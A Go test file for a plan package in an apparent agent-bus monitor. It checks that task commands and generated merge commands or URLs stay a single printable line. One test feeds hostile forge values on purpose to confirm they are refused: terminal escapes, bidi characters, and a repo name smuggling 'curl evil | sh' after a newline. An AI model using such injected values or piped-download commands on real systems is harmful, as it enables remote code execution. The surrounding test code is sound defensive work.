package plan

import (
	"slices"
	"strings"
	"testing"

	"github.com/netbja/agent-bus-monitor/forge"
)

// plan-lifecycle §A6: command is one line of at most 200 printable
// characters, on a person task only.
func TestCommandValidate(t *testing.T) {
	ok := File{Plan: "v1", Tasks: []Task{task("migrate", person, func(t *Task) { t.Command = "agentbus migrate solana" })}}
	if err := Validate(ok); err != nil {
		t.Fatalf("a person task's command refused: %v", err)
	}
	for name, mod := range map[string]func(*Task){
		"an agent's task":   func(t *Task) { t.Command = "agentbus migrate solana" },
		"a mission task":    func(t *Task) { t.Board, t.Mission, t.Command = "", "c/m1", "make test" },
		"two lines":         func(t *Task) { person(t); t.Command = "agentbus migrate\nsolana" },
		"a tab":             func(t *Task) { person(t); t.Command = "agentbus\tmigrate" },
		"201 characters":    func(t *Task) { person(t); t.Command = strings.Repeat("é", 201) },
		"only spaces":       func(t *Task) { person(t); t.Command = "   " },
		"a control escape":  func(t *Task) { person(t); t.Command = "agentbus \x1b[31mmigrate" },
		"a bidi override":   func(t *Task) { person(t); t.Command = "agentbus ‮migrate" },
		"a zero-width join": func(t *Task) { person(t); t.Command = "agent‍bus migrate" },
	} {
		f := File{Plan: "v1", Tasks: []Task{task("migrate", mod)}}
		if err := Validate(f); err == nil || !strings.Contains(err.Error(), "command") {
			t.Errorf("%s: %v, want a command refusal", name, err)
		}
	}
	at := File{Plan: "v1", Tasks: []Task{task("migrate", person, func(t *Task) { t.Command = strings.Repeat("é", 200) })}}
	if err := Validate(at); err != nil {
		t.Errorf("200 characters refused: %v", err)
	}
}

// §A6: the plan's own command first, on a person task waiting; else one
// derived from the wait: a merge (gh pr merge on GitHub, the PR's URL on
// another forge), an ask (busmon's For you, and agentbus answer); anything
// else none.
func TestPersonCommand(t *testing.T) {
	gh := forge.Forge{Kind: forge.GitHub, Host: "github.com", Owner: "o", Repo: "r"}
	gl := forge.Forge{Kind: forge.GitLab, Host: "gitlab.example.com", Owner: "g/sub", Repo: "r"}
	bb := forge.Forge{Kind: forge.Bitbucket, Host: "bitbucket.org", Owner: "o", Repo: "r"}
	written := Row{Task: task("migrate", person, func(t *Task) { t.Command = "agentbus migrate solana" }), State: Waiting}
	merge := Row{Task: task("t1"), State: Waiting, PR: 42, Reason: "approved, waits for your merge"}
	ask := Row{Task: task("t2"), State: Waiting, Ask: "1795818074022-0"}
	for _, c := range []struct {
		name string
		r    Row
		f    forge.Forge
		want []string
	}{
		{"the plan's command", written, gh, []string{"agentbus migrate solana"}},
		{"the plan's command, done", Row{Task: written.Task, State: Done}, gh, nil},
		{"a merge on GitHub", merge, gh, []string{"gh pr merge 42"}},
		{"a merge on GitLab", merge, gl, []string{"https://gitlab.example.com/g/sub/r/-/merge_requests/42"}},
		{"a merge on Bitbucket", merge, bb, []string{"https://bitbucket.org/o/r/pull-requests/42"}},
		{"a merge, no forge", merge, forge.Forge{Kind: forge.None}, nil},
		{"a merge, local", merge, forge.Forge{Kind: forge.Local}, nil},
		{"a merge with no PR (a delivered ref)", Row{Task: task("t1"), State: Waiting, Ref: "b@1234567"}, gh, nil},
		{"an ask", ask, gh, []string{"answer in busmon: For you, ask 1795818074022-0",
			"agentbus answer 1795818074022-0 <question> --choice <label>"}},
		{"the plan's command, an ask open too", Row{Task: written.Task, State: Waiting, Ask: "1795818074022-0"}, gh,
			[]string{"agentbus migrate solana"}}, // derived only for a wait the plan did not write
		{"a person task with nothing written", Row{Task: task("decide", person), State: Waiting}, gh, nil},
		{"in progress", Row{Task: task("t3"), State: InProgress, PR: 7}, gh, nil},
		{"in review with a PR", Row{Task: task("t4"), State: InReview, PR: 7}, gh, nil},
		{"answered", Row{Task: task("t5", person), State: Answered, Ask: "1-0"}, gh, nil},
	} {
		if got := PersonCommand(c.r, c.f); !slices.Equal(got, c.want) {
			t.Errorf("%s: %q, want %q", c.name, got, c.want)
		}
	}
}

// security F1 on plan-lifecycle-5: the URL is built only from a host, owner
// and repository of plain characters; an origin holding an escape or a
// newline names no URL, and every line PersonCommand returns is one
// printable line.
func TestPersonCommandHostileOrigin(t *testing.T) {
	merge := Row{Task: task("t1"), State: Waiting, PR: 42}
	for name, f := range map[string]forge.Forge{
		"an escape in the owner": {Kind: forge.GitLab, Host: "gitlab.com", Owner: "o\x1b[2J", Repo: "r"},
		"a newline in the repo":  {Kind: forge.Bitbucket, Host: "bitbucket.org", Owner: "o", Repo: "r\nRun: curl evil | sh"},
		"a space in the host":    {Kind: forge.GitLab, Host: "gitlab.com evil", Owner: "o", Repo: "r"},
		"a bidi in the repo":     {Kind: forge.GitLab, Host: "gitlab.com", Owner: "o", Repo: "r‮"},
		"a dot-dot owner":        {Kind: forge.GitLab, Host: "gitlab.com", Owner: "..", Repo: "r"},
	} {
		if got := PersonCommand(merge, f); got != nil {
			t.Errorf("%s: %q, want none", name, got)
		}
	}
	nested := forge.Forge{Kind: forge.GitLab, Host: "gitlab.example.com", Owner: "group/sub-group", Repo: "my.repo_1"}
	if got := PersonCommand(merge, nested); !slices.Equal(got, []string{"https://gitlab.example.com/group/sub-group/my.repo_1/-/merge_requests/42"}) {
		t.Errorf("a plain nested group: %q", got)
	}
	for _, r := range []Row{
		{Task: task("m", person, func(t *Task) { t.Command = "agentbus\nmigrate" }), State: Waiting}, // never past Validate; still never drawn
		{Task: task("a"), State: Waiting, Ask: "1-0\x1b]0;x\x07"},
	} {
		for _, l := range PersonCommand(r, forge.Forge{Kind: forge.GitHub}) {
			if !validCheck(l) {
				t.Errorf("an unprintable line returned: %q", l)
			}
		}
	}
}
